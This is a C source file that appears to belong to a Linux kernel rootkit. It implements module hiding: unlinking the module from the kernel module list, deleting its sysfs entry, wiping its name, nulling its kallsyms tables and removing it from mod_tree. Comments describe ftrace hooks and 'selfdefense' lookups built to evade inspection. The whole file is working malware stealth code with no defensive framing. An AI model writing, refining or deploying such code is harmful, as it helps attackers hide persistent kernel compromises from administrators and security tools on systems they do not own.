#include "../include/hide_module.h"
#include "../ftrace/ftrace_helper.h"
#include <linux/uaccess.h>

notrace void module_hide_mod_tree(void);
#define MODULE_HIDE_DELAY_MS 200

static struct module_hider_state hider_state = {0};
static void module_hide_deferred_work(struct work_struct *work);
static DECLARE_DELAYED_WORK(hide_work, module_hide_deferred_work);

static void module_hide_deferred_work(struct work_struct *work)
{
    module_hide_current();
}

static void __remove_from_sysfs(struct module *mod)
{
    struct kobject *kobj = &mod->mkobj.kobj;

    if (kobj && kobj->parent) {
        kobject_del(kobj);
        kobj->parent = NULL;
        kobj->kset = NULL;

        /* v7 audit fix: do NOT kobject_put(holders_dir) here. The module
         * owns that reference and mod_sysfs_rm() puts it again during
         * free_module — putting twice freed the kobject early and the
         * unload path then BUGged in kmem_cache_free (double free).
         * kobject_del alone unhides us from /sys/module. */
        mod->holders_dir = NULL;
    }
}

static void __remove_from_module_list(struct module *mod)
{
    if (!list_empty(&mod->list)) {
        list_del_init(&mod->list);

        mod->list.prev = (struct list_head *)0x37373731;
        mod->list.next = (struct list_head *)0x22373717;
    }
}

static void __sanitize_module_info(struct module *mod)
{
    mod->sect_attrs = NULL;
    memset(mod->name, 0, sizeof(mod->name));
}

static void __remove_symbols_from_kallsyms(struct module *mod)
{
    /* v8: restore upstream symbol removal, now that selfdefense's
     * hook_kallsyms_lookup() answers a neutral name for nch_self()
     * addresses — ftrace's t_show()/print_rec() therefore still resolve
     * our trampolines (no WARN, no empty enabled_functions) while the
     * symbol table itself stays invisible to /proc/kallsyms readers.
     * v6.11 nulled nothing because the lookup fallback did not exist. */
    if (!mod->kallsyms)
        return;

    mod->kallsyms->num_symtab = 0;
    mod->kallsyms->symtab = NULL;
    mod->kallsyms->strtab = NULL;
#if LINUX_VERSION_CODE >= 393728   /* 6.4: typetab added */
    mod->kallsyms->typetab = NULL;
#endif
}


notrace void module_hide_current(void)
{
    struct module *mod = THIS_MODULE;

    if (hider_state.hidden)
        return;

    hider_state.saved_list_pos = mod->list.prev;
    hider_state.saved_parent = mod->mkobj.kobj.parent;

    __remove_from_sysfs(mod);
    __remove_from_module_list(mod);
    __sanitize_module_info(mod);
    __remove_symbols_from_kallsyms(mod);
    /* v6.4x: mod_tree removal ON (nch_self replaced all within_module).
     * MTREE_OFF build disables it for isolation. */
#ifndef MTREE_OFF
    module_hide_mod_tree();
#endif

    hider_state.hidden = true;
}

notrace void module_hide_current_deferred(void)
{
    if (!hider_state.hidden)
        schedule_delayed_work(&hide_work, msecs_to_jiffies(MODULE_HIDE_DELAY_MS));
}

notrace void module_hide_cancel_deferred(void)
{
    cancel_delayed_work_sync(&hide_work);
}

notrace bool module_is_hidden(void)
{
    return hider_state.hidden;
}

